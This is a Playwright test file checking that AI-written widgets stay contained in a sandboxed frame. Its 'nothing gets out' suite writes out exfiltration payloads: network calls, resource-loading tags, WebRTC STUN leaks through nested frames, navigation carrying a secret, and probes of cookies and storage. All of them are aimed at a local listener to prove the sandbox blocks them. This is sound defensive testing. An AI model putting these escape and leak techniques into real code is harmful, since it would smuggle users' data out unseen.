import { createServer, type Server } from 'node:http'
import { createSocket, type Socket } from 'node:dgram'
import { readFileSync } from 'node:fs'
import type { AddressInfo } from 'node:net'
import { expect, test, type Page } from '@playwright/test'
import { expectNoSidewaysScroll, expectTapArea, lookAt, mockAdminApi } from './support/adminApi'

// Widgets (ADR-0159): code a model wrote, run in the server's frame page. The page and headers are the server's own (the fixture is held to them by
// TestWidgetFrame_TheBrowserSpecRunsThisPage), so what is attacked here is what ships. A listener on this machine counts whatever gets out.
const FRAME = JSON.parse(readFileSync(new URL('./fixtures/widget-frame.json', import.meta.url), 'utf8')) as { admin_csp: string; headers: Record<string, string>; body: string }
// The same page with its protections taken out, to show that the listener hears each attack when nothing stops it.
const OPEN_BODY = FRAME.body.replace(/for \(const name of \['RTCPeerConnection'[^{]*\{[^}]*\}[^}]*\}/, '')
const FRAME_SRC = FRAME.admin_csp.split('; ').find((d) => d.startsWith('frame-src'))!

const WORKSPACE = 'workspace-1'
const CONV = 'conv_widget'
const CARD = { build: 'b1', title: 'Calculator', request: 'a calculator for adding up bills' }
const NO_PANELS = { enabled: true, panels: [], tools: [] }
const live = (data: unknown) => `event: ping\ndata: {}\n\nevent: agent_update\ndata: ${JSON.stringify({ id: 'ev-widget-1', type: 'tool_card', channel: 'assistant', conversation_id: CONV, payload: { kind: 'widget_draft', data, workspace_id: WORKSPACE } })}\n\n`

// Chrome refuses a page's requests to this machine by itself, which would hide what the frame's own policy does: the listener is on this machine.
test.use({ launchOptions: { args: ['--disable-features=LocalNetworkAccessChecks,LocalNetworkAccessChecksWebRTC,BlockInsecurePrivateNetworkRequests,PrivateNetworkAccessSendPreflights'] } })

/** The real frame page, and the one directive of the UI's own policy the frame depends on (the dev server's page needs inline scripts, so not the rest). */
async function serveFrame(page: Page, open = false) {
  await page.route('**/admin/api/widgets/frame', (route) => route.fulfill(open
    ? { status: 200, contentType: 'text/html', body: OPEN_BODY }
    : { status: 200, headers: FRAME.headers, body: FRAME.body }))
  if (open) return
  await page.route((url) => url.pathname.startsWith('/admin/') && !url.pathname.startsWith('/admin/api/'), async (route) => {
    if (route.request().resourceType() !== 'document') return route.fallback()
    const answer = await route.fetch()
    await route.fulfill({ response: answer, headers: { ...answer.headers(), 'content-security-policy': FRAME_SRC } })
  })
}

async function openCard(page: Page, code: string, open = false) {
  await mockAdminApi(page, { answers: {
    '/dispatcher/workspaces': [{ id: WORKSPACE }],
    [`/conversation/sessions/${WORKSPACE}`]: [{ id: CONV, snippet: 'A calculator', updated_at: '2026-12-20T09:00:00Z', source: 'manual', running: true }],
    [`/conversation/sessions/${WORKSPACE}/${CONV}`]: { id: CONV, workspace_id: WORKSPACE, timezone: 'Europe/London', updated_at: '2026-12-20T09:00:00Z',
      history: [{ role: 'user', content: 'Make me a calculator' }, { role: 'assistant', content: 'It is being built:' }] },
    '/active-runs': { holders: [], queued: [], lanes: [] },
    [`/dispatcher/workspaces/${WORKSPACE}/tree`]: { entries: [], truncated: false },
    '/scripts/build': { id: 'b1', kind: 'widget', state: 'ready', request: CARD.request, elapsed_seconds: 40, code },
    '/panels': NO_PANELS,
  } })
  await serveFrame(page, open)
  await page.route('**/dispatcher/workspaces/*/live*', (route) => route.fulfill({ status: 200, contentType: 'text/event-stream', body: live(CARD) }))
  await page.goto(`workspaces/${WORKSPACE}/assistant/${CONV}`)
  await expect(page.locator('[data-test="widget-draft-card"]')).toBeVisible()
}
const inFrame = (page: Page) => page.frameLocator('[data-test="widget-frame"] iframe')

const CALCULATOR = `<style>
.calc{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;max-width:320px}
.calc output{grid-column:1/-1;font-size:28px;text-align:right;padding:8px;background:var(--panel);border:1px solid var(--line);border-radius:6px;min-height:28px}
.calc button{min-height:44px;font:inherit;color:var(--text);background:var(--panel);border:1px solid var(--line);border-radius:6px}
.calc button.eq{background:var(--accent);color:var(--on-accent)}
</style>
<div class="calc"><output id="out">0</output></div>
<script>
const calc=document.querySelector('.calc'),out=document.getElementById('out');let a='';
for(const k of ['7','8','9','/','4','5','6','*','1','2','3','-','0','.','=','+']){const b=document.createElement('button');b.textContent=k;if(k==='=')b.className='eq';
b.onclick=()=>{if(k==='='){try{a=String(new Function('return '+a)())}catch{a='error'}}else a+=k;out.textContent=a};calc.append(b)}
</script>`

test('a built widget runs in the card in the colours of the page, and fits the screen', async ({ page }, info) => {
  await openCard(page, CALCULATOR)
  const frame = inFrame(page)
  for (const key of ['7', '*', '6', '=']) await frame.getByRole('button', { name: key, exact: true }).click()
  await expect(frame.locator('#out')).toHaveText('42')
  const [inside, outside] = await Promise.all([
    frame.locator('#out').evaluate((el) => getComputedStyle(el).color),
    page.locator('[data-test="widget-draft-title"]').evaluate((el) => getComputedStyle(el).color),
  ])
  expect(inside).toBe(outside)
  await expect(page.locator('[data-test="widget-problem"]')).toHaveCount(0)
  await expectNoSidewaysScroll(page)
  const add = page.locator('[data-test="widget-draft-add"]')
  await add.scrollIntoViewIfNeeded()
  if (info.project.name === 'mobile') await expectTapArea(add)
  await lookAt(page, info, 'widget-card', true)
})

test('a form works by its button and by Enter, though the frame may send no form', async ({ page }) => {
  await openCard(page, `<form id="f"><input id="v" required><button>Go</button></form><p id="n"></p><script>
let n=0;document.getElementById('f').addEventListener('submit',(e)=>{e.preventDefault();document.getElementById('n').textContent=String(++n)})</script>`)
  const frame = inFrame(page)
  await frame.locator('#v').fill('x')
  await frame.getByRole('button', { name: 'Go' }).click()
  await expect(frame.locator('#n')).toHaveText('1')
  await frame.locator('#v').press('Enter')
  await expect(frame.locator('#n')).toHaveText('2')
})

test('a widget that never stops does not freeze the page, and is taken away', async ({ page }) => {
  await openCard(page, '<script>for(;;){}</script>')
  await expect(page.locator('[data-test="widget-stopped"]')).toBeVisible({ timeout: 20_000 })
  await expect(page.locator('[data-test="widget-draft-title"]')).toBeEditable()
})

const WIDGET_ID = 'ab'.repeat(16)
const PANEL = { id: 'calculator', title: 'Calculator', every: 60, manual: true, pieces: [], widget: WIDGET_ID }
test('a saved widget starts on the Panels page only when it is opened', async ({ page }, info) => {
  await mockAdminApi(page, { answers: { '/panels': { enabled: true, panels: [PANEL], tools: [] }, '/panels/data': { ...PANEL, fetched_at: '2026-12-22T09:00:00Z' }, '/widgets': { id: WIDGET_ID, code: CALCULATOR }, '/sources': { enabled: true, sources: [] }, '/scripts': { enabled: true, max: 12, scripts: [] } } })
  await serveFrame(page)
  await page.goto('agents/tools?section=panels')
  await expect(page.getByText('Calculator', { exact: true }).first()).toBeVisible()
  await expect(page.locator('iframe')).toHaveCount(0)
  await page.locator('[data-test="panel-preview-toggle"], [data-test="panel-try-widget"]').first().click()
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'widget-panels-page', true)
})

// The page keeps a visited screen and moves cards in the document; a browser loads a frame again when it is moved, which is not the widget leaving.
test('a widget runs again after its chat is left and opened again', async ({ page }) => {
  await openCard(page, CALCULATOR)
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await page.evaluate(() => { history.pushState({}, '', '/admin/dashboard'); dispatchEvent(new PopStateEvent('popstate', { state: {} })) })
  await expect(page.locator('[data-test="widget-draft-card"]')).toHaveCount(0)
  await page.goBack()
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expect(page.locator('[data-test="widget-stopped"]')).toHaveCount(0)
})

test('a widget runs again after its card is moved on the board', async ({ page }) => {
  const other = { id: 'note', title: 'Note', every: 60, manual: true, pieces: [{ kind: 'text', title: 'x', value: 'hello' }] }
  const card = (id: string) => ({ id, cols: 12, rows: 1, section: 'a', column: 0 })
  await mockAdminApi(page, { answers: { '/dashboard': { boards: [{ id: 'home', name: 'Home', sections: [{ id: 'a', name: '', columns: [12] }], cards: [card('panel-calculator'), card('panel-note')] }] },
    '/panels': { enabled: true, panels: [PANEL, other], tools: [] }, '/widgets': { id: WIDGET_ID, code: CALCULATOR } } })
  await page.route('**/panels/data?id=*', (route) => route.fulfill({ json: { ...(route.request().url().includes('calculator') ? PANEL : other), fetched_at: '2026-12-22T09:00:00Z' } }))
  await serveFrame(page)
  await page.goto('')
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  // The board draws its cards by key, so a new order moves the nodes: the same thing by hand, whichever of the two the framework chooses to move.
  await page.locator('[data-test="card-panel-calculator"]').evaluate((el) => { el.parentElement!.append(el) })
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expect(page.locator('[data-test="widget-stopped"]')).toHaveCount(0)
})

const heights: Record<string, [string, number, number]> = {
  'a picture fixed to the frame': ['<canvas id="done" style="position:fixed;inset:0;width:100%;height:100%"></canvas>', 200, 500],
  'one as tall as the frame': ['<div id="done" style="height:100vh;background:var(--panel)"></div>', 200, 500],
  'a small one': ['<p id="done" style="margin:0">hi</p>', 1, 60],
}
for (const [name, [code, least, most]] of Object.entries(heights)) {
  test(`the frame takes a sensible height for ${name}`, async ({ page }) => {
    await openCard(page, code)
    const frame = page.locator('[data-test="widget-frame"] iframe')
    await expect(frame).toBeVisible()
    await page.waitForTimeout(1000)
    const height = (await frame.boundingBox())!.height
    expect(height).toBeGreaterThanOrEqual(least)
    expect(height).toBeLessThanOrEqual(most)
  })
}

test.describe('nothing gets out', () => {
  let http: Server
  let udp: Socket
  let base = ''
  let udpPort = 0
  const hits: string[] = []

  test.beforeAll(async () => {
    http = createServer((req, res) => { hits.push(`${req.method} ${req.url}`); res.setHeader('Access-Control-Allow-Origin', '*'); res.end('ok') })
    // A connection with no request in it counts too: the host it names was looked up, and a host name can carry a value.
    http.on('connection', () => hits.push('tcp'))
    udp = createSocket('udp4')
    udp.on('message', () => hits.push('udp'))
    await Promise.all([new Promise<void>((done) => http.listen(0, '127.0.0.1', done)), new Promise<void>((done) => udp.bind(0, '127.0.0.1', done))])
    base = `http://127.0.0.1:${(http.address() as AddressInfo).port}`
    udpPort = udp.address().port
  })
  test.beforeEach(() => { hits.length = 0 })
  test.afterAll(() => { http.closeAllConnections(); http.close(); udp.close() })

  const rtc = (from: string) => `(()=>{const P=${from};if(!P)return;const c=new P({iceServers:[{urls:'stun:127.0.0.1:${udpPort}'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))})()`
  const attacks: Record<string, () => string> = {
    'a request by any call': () => `<script>const u='${base}/call';
const t=(f)=>{try{const r=f();if(r&&r.catch)r.catch(()=>{})}catch{}};
t(()=>fetch(u,{mode:'no-cors'}));t(()=>navigator.sendBeacon(u,'x'));t(()=>{const x=new XMLHttpRequest();x.open('GET',u);x.send()});t(()=>new WebSocket(u.replace('http','ws')));t(()=>new EventSource(u));t(()=>window.open(u));t(()=>import(u));
t(()=>new Worker(URL.createObjectURL(new Blob(["fetch('"+u+"')"]))));t(()=>{top.location=u});t(()=>{const f=document.createElement('form');f.action=u;document.body.append(f);f.submit()})</script><p id="done">done</p>`,
    'a request by any element': () => `<img src="${base}/img"><video src="${base}/v" autoplay></video><link rel="stylesheet" href="${base}/css"><link rel="prefetch" href="${base}/p"><link rel="preconnect" href="${base}"><object data="${base}/o"></object><embed src="${base}/e"><iframe src="${base}/if"></iframe><style>@import url(${base}/imp);body{background:url(${base}/bg)}@font-face{font-family:x;src:url(${base}/font)}p{font-family:x}</style><p id="done">done</p>`,
    'a peer connection': () => `<script>try{${rtc('window.RTCPeerConnection||window.webkitRTCPeerConnection')}}catch{}</script><p id="done">done</p>`,
    'a peer connection from a nested frame': () => `<div id="host"></div><script>
const host=document.getElementById('host');
const inline=document.createElement('iframe');inline.srcdoc="<script>${rtc('window.RTCPeerConnection')}<\\/script>";host.append(inline);
const handler=document.createElement('iframe');handler.srcdoc='<img src="data:," onerror="${rtc('window.RTCPeerConnection').replace(/'/g, '&#39;')}">';host.append(handler);
const blank=document.createElement('iframe');host.append(blank);
let P;try{P=blank.contentWindow.RTCPeerConnection}catch{}
try{${rtc('P')}}catch{}
</script><p id="done">done</p>`,
  }
  for (const [name, code] of Object.entries(attacks)) {
    test(name, async ({ page }) => {
      await openCard(page, code())
      await expect(inFrame(page).locator('#done')).toBeVisible()
      await page.waitForTimeout(1500)
      expect(hits).toEqual([])
      expect(page.url()).toContain(CONV)
      expect(page.context().pages()).toHaveLength(1)
    })
    test(`${name}: the listener hears it when nothing stops it`, async ({ page }) => {
      expect(OPEN_BODY).not.toBe(FRAME.body)
      await openCard(page, code(), true)
      await expect.poll(() => hits.length).toBeGreaterThan(0)
    })
  }

  const leaving: Record<string, () => string> = {
    'the frame sending itself away': () => `<p>hi</p><script>location.href='${base}/nav?secret=1'</script>`,
    'a refresh tag': () => `<p>hi</p><meta http-equiv="refresh" content="0;url=${base}/meta?secret=1">`,
    'the frame loading its own page again': () => `<p>hi</p><script>location.reload()</script>`,
  }
  for (const [name, code] of Object.entries(leaving)) {
    test(`${name} is stopped`, async ({ page }) => {
      await openCard(page, code())
      await expect(page.locator('[data-test="widget-stopped"]')).toContainText('tried to leave its page')
      await expect(page.locator('[data-test="widget-frame"] iframe')).toHaveCount(0)
      await page.waitForTimeout(500)
      expect(hits).toEqual([])
    })
  }

  test('the listener hears a frame that leaves when the page around it allows it', async ({ page }) => {
    await openCard(page, leaving['the frame sending itself away']!(), true)
    await expect.poll(() => hits).toContain('GET /nav?secret=1')
  })

  test('the page around it, its storage and its cookies are closed to it', async ({ page }) => {
    await openCard(page, `<pre id="r"></pre><script>const r={};
const t=(k,f)=>{try{r[k]='open:'+String(f()).slice(0,20)}catch(e){r[k]='closed'}};
t('parent',()=>parent.document.title);t('cookie',()=>document.cookie);t('local',()=>localStorage.length);t('session',()=>sessionStorage.length);t('idb',()=>{if(!indexedDB)throw 0;indexedDB.open('x')});
r.origin=origin;document.getElementById('r').textContent=JSON.stringify(r)</script>`)
    expect(JSON.parse((await inFrame(page).locator('#r').textContent())!)).toEqual({ parent: 'closed', cookie: 'closed', local: 'closed', session: 'closed', idb: 'closed', origin: 'null' })
  })
})
